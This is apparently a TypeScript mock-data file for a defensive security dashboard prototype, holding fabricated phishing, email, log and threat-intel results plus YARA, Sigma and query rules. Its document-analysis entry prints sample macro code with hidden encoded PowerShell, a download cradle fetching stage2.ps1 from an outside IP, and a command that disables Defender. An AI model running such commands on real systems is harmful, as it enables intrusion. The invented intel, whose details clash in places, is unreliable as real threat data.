// ============================================================
// COMPREHENSIVE MOCK DATA FOR CYBER SHARK PROTOTYPE
// ============================================================

export const MITRE_TECHNIQUES = [
  { id: 'T1566.001', name: 'Spearphishing Attachment', tactic: 'Initial Access', color: '#ef4444' },
  { id: 'T1566.002', name: 'Spearphishing Link', tactic: 'Initial Access', color: '#ef4444' },
  { id: 'T1059.001', name: 'PowerShell', tactic: 'Execution', color: '#f97316' },
  { id: 'T1059.003', name: 'Windows Command Shell', tactic: 'Execution', color: '#f97316' },
  { id: 'T1547.001', name: 'Registry Run Keys', tactic: 'Persistence', color: '#eab308' },
  { id: 'T1055', name: 'Process Injection', tactic: 'Defense Evasion', color: '#8b5cf6' },
  { id: 'T1003', name: 'OS Credential Dumping', tactic: 'Credential Access', color: '#ec4899' },
  { id: 'T1082', name: 'System Information Discovery', tactic: 'Discovery', color: '#06b6d4' },
  { id: 'T1486', name: 'Data Encrypted for Impact', tactic: 'Impact', color: '#dc2626' },
  { id: 'T1071', name: 'Application Layer Protocol', tactic: 'C2', color: '#7c3aed' },
]

// ---- Screenshot Analysis Mock Results ----
export const SCREENSHOT_RESULTS = {
  phishing: {
    riskScore: 94,
    threatLevel: 'critical' as const,
    confidence: 97,
    analysisTime: 2.3,
    detectedThreats: [
      { type: 'Fake Login Page', severity: 'critical', description: 'Microsoft 365 login page clone with pixel-perfect brand impersonation' },
      { type: 'Credential Harvesting', severity: 'critical', description: 'Form action points to external server: hxxp://185.220.101.45/collect.php' },
      { type: 'Typosquatting Domain', severity: 'high', description: 'Domain uses Cyrillic lookalike characters in URL bar' },
      { type: 'Urgency Social Engineering', severity: 'medium', description: '"Your account will be suspended in 24 hours" — false urgency tactic' },
      { type: 'Fake SSL Indicator', severity: 'medium', description: 'Green padlock displayed but certificate is self-signed' },
      { type: 'Brand Impersonation', severity: 'high', description: 'Microsoft logo, font, and color scheme perfectly replicated' },
    ],
    iocs: [
      { type: 'URL', value: 'hxxp://185.220.101.45/collect.php', severity: 'critical' },
      { type: 'IP', value: '185.220.101.45', severity: 'critical' },
      { type: 'Domain', value: 'mіcrosoft-login.com', severity: 'critical' },
      { type: 'Email', value: 'noreply@mіcrosoft-login.com', severity: 'high' },
    ],
    mitreTechniques: ['T1566.002', 'T1056.003', 'T1598.003'],
    recommendations: [
      'Block domain mіcrosoft-login.com at DNS/proxy level immediately',
      'Report URL to Microsoft MSRC and Google SafeBrowsing',
      'Alert users to not enter credentials on this page',
      'Submit screenshot to PhishTank and OpenPhish',
      'Add IOCs to SIEM blocking rules',
    ],
    summary: 'This screenshot shows a highly convincing Microsoft 365 phishing page. The attackers have replicated the Microsoft login UI with 97% visual accuracy, including the company logo, color scheme, and form layout. The credential harvesting endpoint is hosted on a known malicious IP (185.220.101.45) associated with multiple phishing campaigns. Immediate action required.',
  },
  clean: {
    riskScore: 4,
    threatLevel: 'clean' as const,
    confidence: 99,
    analysisTime: 1.1,
    detectedThreats: [],
    iocs: [],
    mitreTechniques: [],
    recommendations: ['No action required. Page appears legitimate.'],
    summary: 'Screenshot appears to be a legitimate web page with no indicators of phishing, credential harvesting, or social engineering.',
  },
}

// ---- URL Analysis Mock Results ----
export const URL_RESULTS = {
  malicious: {
    riskScore: 96,
    threatLevel: 'critical' as const,
    url: 'http://microsofft-login.ru/secure/auth',
    analysisTime: 3.7,
    checks: {
      ssl: { status: 'fail', detail: 'No HTTPS — plain HTTP used for login form' },
      domainAge: { status: 'fail', detail: 'Domain registered 3 days ago (2025-06-23)' },
      whois: { status: 'suspicious', detail: 'Registrar: Namecheap. Privacy protected. Russian TLD (.ru)' },
      typosquatting: { status: 'fail', detail: 'Matches "microsoft" with doubled letter "f" — typosquat' },
      blacklist: { status: 'fail', detail: 'Listed on: Google SafeBrowsing, PhishTank, OpenPhish, URLhaus' },
      virusTotal: { status: 'fail', detail: '58/94 engines flag as malicious — PhishingKit.MicrosoftAuth' },
      dns: { status: 'suspicious', detail: 'A: 185.220.101.45 — Tor exit node / abuse history' },
      redirect: { status: 'fail', detail: 'Redirects to /collect.php?id=3928 after form submit' },
      certificate: { status: 'fail', detail: 'Self-signed cert. Issuer: localhost. Expired 2024-01-01' },
      geoip: { status: 'suspicious', detail: 'Hosted in: Moscow, RU — AS: Selectel LLC' },
    },
    iocs: [
      { type: 'URL', value: 'http://microsofft-login.ru/secure/auth', severity: 'critical' },
      { type: 'URL', value: 'http://microsofft-login.ru/collect.php', severity: 'critical' },
      { type: 'IP', value: '185.220.101.45', severity: 'critical' },
      { type: 'Domain', value: 'microsofft-login.ru', severity: 'critical' },
      { type: 'Hash', value: 'a3f9d8c1b2e4567890abcdef12345678', severity: 'high' },
    ],
    dnsRecords: [
      { type: 'A', value: '185.220.101.45', ttl: '300' },
      { type: 'MX', value: 'mail.microsofft-login.ru', ttl: '3600' },
      { type: 'NS', value: 'dns1.registrar-servers.com', ttl: '86400' },
    ],
    mitreTechniques: ['T1566.002', 'T1598.003', 'T1071.001'],
    recommendations: [
      'Block domain and IP at firewall/proxy immediately',
      'Submit to Google SafeBrowsing and VirusTotal',
      'Alert all users who may have visited this URL',
      'Check SIEM logs for connections to 185.220.101.45',
      'Report to CISA and local CERT',
    ],
    summary: 'This URL is a highly active Microsoft phishing site. Domain registered 3 days ago, flagged by 58/94 VirusTotal engines, using HTTP only, and hosting a credential harvesting script. The typosquatted domain (microsofft-login.ru) is designed to deceive inattentive users. Immediate blocking is required.',
  },
  clean: {
    riskScore: 2,
    threatLevel: 'clean' as const,
    url: 'https://www.github.com',
    analysisTime: 1.4,
    checks: {
      ssl: { status: 'pass', detail: 'Valid TLS 1.3 certificate. Issued by DigiCert. Valid until 2026-03-15' },
      domainAge: { status: 'pass', detail: 'Domain registered 1992-04-18 (33 years old)' },
      whois: { status: 'pass', detail: 'GitHub, Inc. — 88 Colin P Kelly Jr St, San Francisco, CA' },
      typosquatting: { status: 'pass', detail: 'No typosquatting indicators detected' },
      blacklist: { status: 'pass', detail: 'Not listed on any threat intelligence feeds' },
      virusTotal: { status: 'pass', detail: '0/94 engines flag as malicious' },
      dns: { status: 'pass', detail: 'A: 140.82.112.4 — GitHub AS36459' },
      redirect: { status: 'pass', detail: 'No suspicious redirects detected' },
      certificate: { status: 'pass', detail: 'EV Certificate. Organization: GitHub, Inc. (US)' },
      geoip: { status: 'pass', detail: 'Hosted in: San Francisco, US — Microsoft/GitHub ASN' },
    },
    iocs: [],
    dnsRecords: [
      { type: 'A', value: '140.82.112.4', ttl: '60' },
      { type: 'AAAA', value: '2606:50c0:8000::153', ttl: '60' },
    ],
    mitreTechniques: [],
    recommendations: ['No action required. URL appears legitimate and safe.'],
    summary: 'This URL resolves to GitHub.com, a legitimate and widely-trusted platform. No threat indicators detected.',
  },
}

// ---- Email Analysis Mock Results ----
export const EMAIL_RESULTS = {
  phishing: {
    riskScore: 91,
    threatLevel: 'critical' as const,
    analysisTime: 2.9,
    sender: {
      display: 'PayPal Security Team <security@paypal.com>',
      actual: 'security@paypa1.com',
      reputation: 'malicious',
      firstSeen: '2025-06-20',
    },
    headers: {
      spf: { result: 'FAIL', detail: 'SPF record does not authorize sender IP 91.234.99.12' },
      dkim: { result: 'FAIL', detail: 'DKIM signature invalid — d=paypa1.com (typosquat domain)' },
      dmarc: { result: 'FAIL', detail: 'DMARC policy: reject. Disposition: quarantine. Message fails.' },
      receivedChain: [
        '91.234.99.12 (Bucharest, Romania) → smtp.paypa1.com',
        'smtp.paypa1.com → mx1.victim.com',
        'mx1.victim.com → inbox',
      ],
    },
    bodyAnalysis: {
      urgencyScore: 95,
      urgencyIndicators: ['Your account will be suspended', '24 hours', 'Immediate action required', 'Verify NOW'],
      phishingLinks: [
        { text: 'Verify My Account', url: 'hxxp://paypa1-verify.com/auth?ref=99238' },
        { text: 'Click here', url: 'hxxp://185.220.101.45/paypal/login.php' },
      ],
      attachments: [],
      languageScore: 'AI-generated — perplexity score 8.2 (likely GPT-generated)',
    },
    becIndicators: [
      'Display name spoofing: "PayPal Security Team" with fraudulent domain',
      'Reply-To mismatch: replies go to attacker@protonmail.com',
      'Pixel tracking: 1x1 image from tracker.emailtrack.su',
    ],
    iocs: [
      { type: 'Domain', value: 'paypa1.com', severity: 'critical' },
      { type: 'Domain', value: 'paypa1-verify.com', severity: 'critical' },
      { type: 'IP', value: '91.234.99.12', severity: 'high' },
      { type: 'IP', value: '185.220.101.45', severity: 'critical' },
      { type: 'URL', value: 'hxxp://paypa1-verify.com/auth?ref=99238', severity: 'critical' },
      { type: 'Email', value: 'security@paypa1.com', severity: 'critical' },
    ],
    mitreTechniques: ['T1566.001', 'T1598.003', 'T1059.003'],
    recommendations: [
      'Block sending domain paypa1.com at email gateway immediately',
      'Quarantine all emails from 91.234.99.12',
      'Alert users who received this email — do not click links',
      'Submit to PhishTank and report to PayPal abuse team',
      'Update email filter rules with IOCs',
    ],
    summary: 'This email is a sophisticated PayPal credential phishing attack using display name spoofing, typosquat domain (paypa1.com), and AI-generated body text. All three email authentication checks (SPF, DKIM, DMARC) fail. Two embedded phishing links point to known malicious infrastructure. Immediate action required.',
  },
}

// ---- Document Analysis Mock Results ----
export const DOCUMENT_RESULTS = {
  malicious: {
    riskScore: 89,
    threatLevel: 'high' as const,
    filename: 'Invoice_Q2_2025.docx',
    fileType: 'Microsoft Word Document',
    fileSize: '284 KB',
    analysisTime: 4.2,
    sha256: 'a3f9d8c1b2e45678901234567890abcdef1234567890abcdef12345678901234',
    md5: '8b4f3a2c1d9e5678abcdef1234567890',
    metadata: {
      author: 'John Smith',
      created: '2025-06-15 09:23:11',
      modified: '2025-06-24 14:55:03',
      lastModifiedBy: 'WORKSTATION-7829',
      revision: 14,
      software: 'Microsoft Office Word 2016',
    },
    macros: {
      detected: true,
      count: 3,
      details: [
        {
          name: 'AutoOpen',
          risk: 'critical',
          description: 'Auto-executes on document open without user interaction',
          code: 'Sub AutoOpen()\n  Dim wsh As Object\n  Set wsh = CreateObject("WScript.Shell")\n  wsh.Run "powershell -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMA...", 0\nEnd Sub',
        },
        {
          name: 'Download_Payload',
          risk: 'critical',
          description: 'Downloads and executes remote payload via PowerShell download cradle',
          code: 'IEX(New-Object Net.WebClient).DownloadString("hxxp://185.220.101.45/stage2.ps1")',
        },
        {
          name: 'Disable_Defender',
          risk: 'high',
          description: 'Attempts to disable Windows Defender real-time protection',
          code: 'Set-MpPreference -DisableRealtimeMonitoring $true',
        },
      ],
    },
    embeddedURLs: [
      { url: 'hxxp://185.220.101.45/stage2.ps1', context: 'PowerShell download cradle in macro', severity: 'critical' },
      { url: 'hxxp://cdn-storage.vercel.app/update.exe', context: 'Stage 2 payload download URL', severity: 'critical' },
      { url: 'https://legitimate-looking.com/track?id=8829', context: 'Tracking pixel', severity: 'medium' },
    ],
    suspiciousKeywords: ['CreateObject', 'WScript.Shell', 'powershell', 'DownloadString', 'base64', 'AutoOpen', 'DisableRealtime'],
    iocs: [
      { type: 'URL', value: 'hxxp://185.220.101.45/stage2.ps1', severity: 'critical' },
      { type: 'URL', value: 'hxxp://cdn-storage.vercel.app/update.exe', severity: 'critical' },
      { type: 'IP', value: '185.220.101.45', severity: 'critical' },
      { type: 'Hash (SHA256)', value: 'a3f9d8c1b2e45678...', severity: 'high' },
    ],
    mitreTechniques: ['T1566.001', 'T1059.001', 'T1059.003', 'T1055', 'T1486'],
    malwareFamily: 'Emotet / QBot dropper variant',
    recommendations: [
      'Do NOT open this document in any environment',
      'Isolate any systems that may have opened this file',
      'Block macro execution via Group Policy immediately',
      'Block URLs and IPs in firewall/proxy',
      'Scan all workstations for IoCs',
      'Consider rollback from clean backup if opened',
    ],
    summary: 'This Word document contains 3 malicious VBA macros that auto-execute on open. The primary macro (AutoOpen) uses a base64-encoded PowerShell download cradle to fetch a second-stage payload from a known malicious IP. This is consistent with Emotet or QBot dropper behavior. Immediate quarantine and incident response required.',
  },
}

// ---- Log Investigation Mock Results ----
export const LOG_RESULTS = {
  windows: {
    riskScore: 72,
    threatLevel: 'high' as const,
    source: 'Windows Security Event Log',
    totalEvents: 14829,
    analysisTime: 6.1,
    timeRange: '2025-06-25 00:00:00 — 2025-06-26 23:59:59',
    anomalies: [
      {
        type: 'Brute Force Attack',
        severity: 'critical',
        count: 247,
        time: '2025-06-25 03:12:44',
        sourceIP: '185.220.101.45',
        detail: '247 failed RDP login attempts in 4 minutes from single IP — brute force pattern',
        eventId: '4625',
      },
      {
        type: 'Successful Login After Brute Force',
        severity: 'critical',
        count: 1,
        time: '2025-06-25 03:16:52',
        sourceIP: '185.220.101.45',
        detail: 'Login succeeded for user "admin" after 247 failures — credentials possibly compromised',
        eventId: '4624',
      },
      {
        type: 'Privilege Escalation',
        severity: 'high',
        count: 3,
        time: '2025-06-25 03:17:15',
        sourceIP: 'localhost',
        detail: 'Process attempted to elevate to SYSTEM privileges using token impersonation',
        eventId: '4672',
      },
      {
        type: 'PowerShell Suspicious Execution',
        severity: 'high',
        count: 8,
        time: '2025-06-25 03:18:02',
        sourceIP: 'localhost',
        detail: 'Encoded PowerShell commands executed — obfuscation detected',
        eventId: '4103',
      },
      {
        type: 'New Service Created',
        severity: 'medium',
        count: 1,
        time: '2025-06-25 03:21:44',
        sourceIP: 'localhost',
        detail: 'New service "WindowsUpdateSvc32" created — likely persistence mechanism',
        eventId: '7045',
      },
      {
        type: 'Account Lockout Wave',
        severity: 'medium',
        count: 12,
        time: '2025-06-25 03:12:44',
        sourceIP: '185.220.101.45',
        detail: '12 accounts locked out during brute force window',
        eventId: '4740',
      },
    ],
    timeline: [
      { time: '03:12:44', event: 'Brute force begins — 185.220.101.45', severity: 'critical' },
      { time: '03:16:52', event: 'Successful auth for "admin"', severity: 'critical' },
      { time: '03:17:15', event: 'Privilege escalation attempt (T1078)', severity: 'high' },
      { time: '03:18:02', event: 'Encoded PowerShell execution', severity: 'high' },
      { time: '03:19:30', event: 'New scheduled task created', severity: 'medium' },
      { time: '03:21:44', event: 'Persistence service installed', severity: 'medium' },
      { time: '03:24:11', event: 'Outbound connection to C2: 91.234.99.12:443', severity: 'critical' },
    ],
    iocs: [
      { type: 'IP', value: '185.220.101.45', severity: 'critical' },
      { type: 'IP', value: '91.234.99.12', severity: 'critical' },
      { type: 'Account', value: 'admin', severity: 'high' },
      { type: 'Process', value: 'WindowsUpdateSvc32.exe', severity: 'high' },
      { type: 'Registry Key', value: 'HKLM\\System\\CurrentControlSet\\Services\\WindowsUpdateSvc32', severity: 'high' },
    ],
    mitreTechniques: ['T1110.001', 'T1078', 'T1055', 'T1059.001', 'T1547.001', 'T1071'],
    incidentSummary: 'A successful brute-force attack against RDP resulted in unauthorized access to the "admin" account at 03:16 UTC. The attacker immediately escalated privileges, executed encoded PowerShell payloads, created a persistence service, and established C2 communication within 12 minutes. This appears to be an automated initial access broker (IAB) operation. Immediate containment required.',
    recommendations: [
      'Immediately isolate affected system from network',
      'Reset "admin" account password and revoke active sessions',
      'Block 185.220.101.45 and 91.234.99.12 at firewall',
      'Remove malicious service WindowsUpdateSvc32',
      'Enable RDP rate limiting and geo-blocking',
      'Enable Enhanced PowerShell logging (ScriptBlock Logging)',
      'Restore from clean backup if system integrity is in question',
    ],
  },
}

// ---- Threat Intelligence Mock Results ----
export const THREAT_INTEL = {
  '185.220.101.45': {
    type: 'IP',
    value: '185.220.101.45',
    riskScore: 98,
    threatLevel: 'critical' as const,
    reputation: 'Malicious',
    firstSeen: '2019-03-14',
    lastSeen: '2025-06-26',
    country: 'Germany (Tor exit node)',
    asn: 'AS24940 — Hetzner Online GmbH',
    isp: 'Hetzner Online GmbH',
    categories: ['Tor Exit Node', 'Brute Force', 'C2 Server', 'Malware Distribution', 'Phishing'],
    malwareFamilies: ['Emotet', 'QBot', 'BlackCat Ransomware', 'Cobalt Strike'],
    campaigns: ['APT28 Infrastructure', 'Lazarus Group C2', 'BlackCat RaaS Campaign 2025'],
    detections: {
      virusTotal: { score: '94/94', status: 'malicious' },
      abuseipdb: { score: '100%', reports: 4829 },
      alienVault: { pulses: 47 },
      shodan: { ports: [80, 443, 1080, 4444, 8080], services: ['HTTP', 'HTTPS', 'SOCKS5'] },
    },
    relatedIocs: [
      { type: 'Domain', value: 'microsofft-login.ru' },
      { type: 'Domain', value: 'paypa1.com' },
      { type: 'URL', value: 'hxxp://185.220.101.45/stage2.ps1' },
      { type: 'Hash', value: 'a3f9d8c1b2e4567890abcdef12345678' },
    ],
  },
  'a3f9d8c1b2e45678': {
    type: 'Hash',
    value: 'a3f9d8c1b2e45678901234567890abcdef1234567890abcdef12345678901234',
    riskScore: 87,
    threatLevel: 'high' as const,
    reputation: 'Malicious',
    firstSeen: '2025-05-12',
    lastSeen: '2025-06-24',
    country: 'N/A',
    asn: 'N/A',
    isp: 'N/A',
    categories: ['Trojan', 'Dropper', 'Ransomware'],
    malwareFamilies: ['Emotet', 'QBot'],
    campaigns: ['Q2 2025 Emotet Wave'],
    detections: {
      virusTotal: { score: '64/72', status: 'malicious' },
      abuseipdb: { score: 'N/A', reports: 0 },
      alienVault: { pulses: 12 },
      shodan: { ports: [], services: [] },
    },
    relatedIocs: [
      { type: 'URL', value: 'hxxp://185.220.101.45/stage2.ps1' },
      { type: 'IP', value: '185.220.101.45' },
    ],
  },
}

// ---- Security Chat Responses ----
export const CHAT_RESPONSES: Record<string, string> = {
  ransomware: `## Ransomware Analysis

Based on the indicators you've provided, this appears to be **BlackCat/ALPHV ransomware** (also known as Noberus).

### Key Characteristics

| Feature | Details |
|---------|---------|
| **Ransomware Family** | BlackCat/ALPHV |
| **Programming Language** | Rust |
| **Target OS** | Windows, Linux, VMware ESXi |
| **Encryption** | ChaCha20 + RSA-4096 |
| **Ransom Model** | RaaS (Ransomware-as-a-Service) |

### MITRE ATT&CK Techniques

- **T1486** — Data Encrypted for Impact
- **T1490** — Inhibit System Recovery (deletes VSS copies)
- **T1489** — Service Stop (stops AV/backup services)
- **T1562.001** — Impair Defenses: Disable or Modify Tools
- **T1071.001** — C2 via Application Layer Protocol (HTTPS)

### Recommended Remediation

\`\`\`powershell
# 1. Isolate the affected system immediately
# 2. Preserve memory dump for forensics
Get-Process | Export-Csv processes.csv
# 3. Check for ransom note
Get-ChildItem -Recurse -Filter "*.txt" | Where-Object {$_.Name -like "*RANSOM*"}
# 4. Identify encrypted files
Get-ChildItem -Recurse | Where-Object {$_.Extension -in ".blackcat",".alphv",".noberus"}
\`\`\`

### Recovery Steps
1. Do NOT pay the ransom — payment success rate is only 65%
2. Restore from offline, verified backup
3. Re-image affected systems from known-good image
4. Rotate all credentials (ransomware actors often exfiltrate before encrypting)
5. File a report with CISA and FBI IC3`,

  mitre: `## MITRE ATT&CK Analysis

The behaviors you've described map to the following techniques:

### Initial Access
- **T1566.001** — Phishing: Spearphishing Attachment
- **T1566.002** — Phishing: Spearphishing Link

### Execution
- **T1059.001** — Command and Scripting Interpreter: PowerShell
\`\`\`powershell
# Observed command pattern (obfuscated):
powershell -nop -w hidden -enc JABjAD0ATgBlAHcA...
\`\`\`

### Persistence
- **T1547.001** — Boot or Logon Autostart: Registry Run Keys
\`\`\`
HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WindowsUpdateSvc32
\`\`\`

### Defense Evasion
- **T1055** — Process Injection
- **T1562.001** — Impair Defenses: Disable or Modify Tools

### Credential Access
- **T1003.001** — OS Credential Dumping: LSASS Memory

### Command and Control
- **T1071.001** — Application Layer Protocol: Web Protocols
- **T1573** — Encrypted Channel`,

  yara: `## YARA Rule Generated

\`\`\`yara
rule CyberShark_Malicious_Macro_Dropper {
    meta:
        description = "Detects malicious Office macro dropper pattern"
        author = "Cyber Shark AI"
        date = "2025-06-26"
        severity = "critical"
        mitre = "T1566.001, T1059.001"
        reference = "Investigation #INV-20250626-001"

    strings:
        $s1 = "AutoOpen" ascii nocase
        $s2 = "WScript.Shell" wide ascii
        $s3 = "DownloadString" wide ascii
        $s4 = "powershell" wide ascii nocase
        $s5 = "-nop" ascii nocase
        $s6 = "-w hidden" ascii nocase
        $s7 = "-enc" ascii nocase
        $hex1 = { 4A 41 42 6A 41 44 30 41 54 67 42 6C }  // base64 decode pattern
        $url1 = "185.220.101.45" ascii
        $url2 = "stage2.ps1" ascii

    condition:
        uint32(0) == 0x504B0304 and  // DOCX/ZIP magic bytes
        (
            (2 of ($s1, $s2, $s3)) and
            (2 of ($s4, $s5, $s6, $s7)) and
            any of ($hex1, $url1, $url2)
        )
}
\`\`\`

**Testing the rule:**
\`\`\`bash
# Install YARA
pip install yara-python

# Test against a file
yara CyberShark_Malicious_Macro_Dropper.yar /path/to/suspicious.docx

# Recursive scan
yara -r CyberShark_Malicious_Macro_Dropper.yar /mnt/evidence/
\`\`\``,

  sigma: `## Sigma Rule Generated

\`\`\`yaml
title: Suspicious PowerShell Encoded Command Execution
id: a1b2c3d4-e5f6-7890-abcd-ef1234567890
status: stable
description: Detects encoded PowerShell execution following failed RDP login attempts
references:
  - https://attack.mitre.org/techniques/T1059/001/
author: Cyber Shark AI
date: 2025/06/26
modified: 2025/06/26
tags:
  - attack.execution
  - attack.t1059.001
  - attack.defense_evasion
  - attack.t1027
logsource:
  product: windows
  service: security
detection:
  selection_rdp_fail:
    EventID: 4625
    LogonType: 10  # RemoteInteractive (RDP)
  selection_powershell:
    EventID: 4103
    ScriptBlockText|contains:
      - '-enc'
      - '-EncodedCommand'
      - 'DownloadString'
      - 'IEX'
      - 'Invoke-Expression'
  timeframe: 5m
  condition: selection_rdp_fail (count >= 5) and selection_powershell
falsepositives:
  - Legitimate admin PowerShell scripts
  - SCCM/Intune management activity
level: high
\`\`\`

**Deploy to SIEM:**
\`\`\`bash
# Convert to Splunk SPL
sigma convert -t splunk -r sigma_rule.yml

# Convert to KQL (Azure Sentinel)
sigma convert -t kusto -r sigma_rule.yml

# Convert to Elasticsearch
sigma convert -t es-qs -r sigma_rule.yml
\`\`\``,

  splunk: `## Splunk SPL Query Generated

\`\`\`spl
| tstats count min(_time) as firstTime max(_time) as lastTime
  from datamodel=Endpoint.Processes
  where Processes.process_name=powershell.exe
    AND (Processes.process=*-enc* OR Processes.process=*-EncodedCommand*
         OR Processes.process=*DownloadString* OR Processes.process=*IEX*)
  by Processes.host Processes.user Processes.parent_process_name Processes.process
| dedup Processes.host
| eval severity=case(
    match(Processes.process, "185\\.220\\.101\\.45"), "critical",
    match(Processes.process, "DownloadString"), "high",
    1=1, "medium"
  )
| table _time Processes.host Processes.user Processes.process severity firstTime lastTime
| sort -firstTime
\`\`\`

**Brute Force Detection Query:**
\`\`\`spl
index=wineventlog EventCode=4625
| bin _time span=1m
| stats count by src_ip, _time
| where count > 10
| join src_ip [
    search index=wineventlog EventCode=4624
    | stats count by src_ip
    | where count > 0
  ]
| eval alert="Brute Force Success: " + src_ip
| table _time src_ip count alert
\`\`\``,

  kql: `## KQL Query for Microsoft Sentinel

\`\`\`kusto
// Detect encoded PowerShell after RDP brute force
let BruteForceIPs =
    SecurityEvent
    | where TimeGenerated > ago(1h)
    | where EventID == 4625 and LogonType == 10
    | summarize FailCount = count(), Accounts = make_set(TargetUserName) by IpAddress, bin(TimeGenerated, 5m)
    | where FailCount > 20
    | project IpAddress, FirstAttempt = TimeGenerated;

SecurityEvent
| where EventID == 4624 and LogonType == 10
| join kind=inner BruteForceIPs on $left.IpAddress == $right.IpAddress
| where TimeGenerated > FirstAttempt
| extend TimeDelta = TimeGenerated - FirstAttempt
| where TimeDelta < 10m
| project TimeGenerated, Computer, IpAddress, TargetUserName, TimeDelta
| extend AlertSeverity = "High"
| extend MITRE = "T1110.001 - Brute Force: Password Guessing"
\`\`\`

**Ransomware Detection:**
\`\`\`kusto
DeviceFileEvents
| where TimeGenerated > ago(24h)
| where ActionType == "FileRenamed"
| where FileName matches regex @"\\.(blackcat|alphv|noberus|locked|encrypted)$"
| summarize FileCount = count(),
            Directories = dcount(FolderPath),
            Files = make_set(FileName, 10)
  by DeviceName, InitiatingProcessFileName, bin(TimeGenerated, 5m)
| where FileCount > 50
| project TimeGenerated, DeviceName, InitiatingProcessFileName, FileCount, Directories
\`\`\``,

  default: `## Cyber Shark AI Security Assistant

I'm your AI-powered cybersecurity analyst. I can help with:

### Available Commands

| Command | Description |
|---------|-------------|
| **"Is this ransomware?"** | Analyze indicators for ransomware family identification |
| **"Explain this alert"** | Break down SIEM/EDR alerts in plain English |
| **"MITRE ATT&CK mapping"** | Map behaviors to ATT&CK framework |
| **"Generate YARA rule"** | Create detection rules for malware samples |
| **"Generate Sigma rule"** | Create SIEM-agnostic detection rules |
| **"Generate Splunk query"** | Create SPL queries for threat hunting |
| **"Generate KQL"** | Create Microsoft Sentinel queries |
| **"What CVE is this?"** | Identify and explain CVEs |
| **"Remediation steps"** | Get incident response playbooks |

### Quick Tips
- Paste raw logs, IOCs, or alert text directly into the chat
- Upload files from any analysis module to get AI insights
- Ask follow-up questions to drill deeper into any finding

*Type a question or paste an artifact to get started →*`,
}

// ---- News Feed Mock Data ----
export const SECURITY_NEWS = [
  {
    id: '1',
    title: 'Critical Zero-Day in Cisco IOS XE Actively Exploited by APT Groups',
    source: 'CISA',
    severity: 'critical',
    time: '2h ago',
    tags: ['zero-day', 'cisco', 'apt'],
    url: '#',
  },
  {
    id: '2',
    title: 'BlackCat Ransomware Gang Claims Healthcare Sector Attack — 450,000 Patient Records Exfiltrated',
    source: 'BleepingComputer',
    severity: 'high',
    time: '4h ago',
    tags: ['ransomware', 'blackcat', 'healthcare'],
    url: '#',
  },
  {
    id: '3',
    title: 'Microsoft Patch Tuesday: 78 Vulnerabilities Fixed Including 4 Critical RCE Flaws',
    source: 'Microsoft Security',
    severity: 'high',
    time: '6h ago',
    tags: ['patch', 'microsoft', 'rce'],
    url: '#',
  },
  {
    id: '4',
    title: 'CISA Adds 3 New Known Exploited Vulnerabilities to Catalog',
    source: 'CISA KEV',
    severity: 'medium',
    time: '8h ago',
    tags: ['cisa', 'kev', 'patch'],
    url: '#',
  },
  {
    id: '5',
    title: 'New Phishing Campaign Uses AI-Generated Voice Cloning to Target Finance Teams',
    source: 'Proofpoint',
    severity: 'medium',
    time: '12h ago',
    tags: ['phishing', 'ai', 'voice'],
    url: '#',
  },
]

// ---- Dashboard threat trend data ----
export const THREAT_TREND_DATA = [
  { date: 'Jun 1', critical: 3, high: 8, medium: 14, low: 22 },
  { date: 'Jun 5', critical: 5, high: 11, medium: 18, low: 19 },
  { date: 'Jun 8', critical: 2, high: 6, medium: 21, low: 25 },
  { date: 'Jun 10', critical: 7, high: 14, medium: 16, low: 18 },
  { date: 'Jun 13', critical: 4, high: 9, medium: 19, low: 23 },
  { date: 'Jun 15', critical: 8, high: 17, medium: 23, low: 15 },
  { date: 'Jun 18', critical: 6, high: 12, medium: 20, low: 21 },
  { date: 'Jun 20', critical: 3, high: 8, medium: 17, low: 26 },
  { date: 'Jun 23', critical: 9, high: 18, medium: 25, low: 14 },
  { date: 'Jun 26', critical: 11, high: 21, medium: 28, low: 12 },
]

export const THREAT_BY_TYPE_DATA = [
  { name: 'Phishing', value: 38, color: '#ef4444' },
  { name: 'Malware', value: 24, color: '#f97316' },
  { name: 'Ransomware', value: 15, color: '#8b5cf6' },
  { name: 'Brute Force', value: 12, color: '#3b82f6' },
  { name: 'Insider Threat', value: 7, color: '#eab308' },
  { name: 'Other', value: 4, color: '#64748b' },
]

export const IOC_STATS = {
  totalScanned: 1247,
  threatsFound: 89,
  blockedThisWeek: 42,
  avgResponseTime: '2.3s',
  topThreatCountry: 'Russia',
  activeCampaigns: 7,
}
